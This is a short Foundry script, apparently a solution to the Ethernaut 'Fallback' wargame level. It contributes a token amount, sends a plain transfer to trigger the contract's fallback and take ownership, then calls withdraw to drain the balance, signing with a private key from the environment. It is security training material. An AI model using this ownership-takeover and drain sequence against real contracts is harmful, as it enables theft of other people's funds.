// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface IFallback {
    function contribute() external payable;
    function withdraw() external;
}

contract FallbackSolve is Script {
    function run(address instance) external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        IFallback level = IFallback(instance);

        vm.startBroadcast(pk);
        level.contribute{value: 0.0001 ether}();
        (bool ok,) = instance.call{value: 0.0001 ether}("");
        require(ok, "plain transfer failed");
        level.withdraw();
        vm.stopBroadcast();
    }
}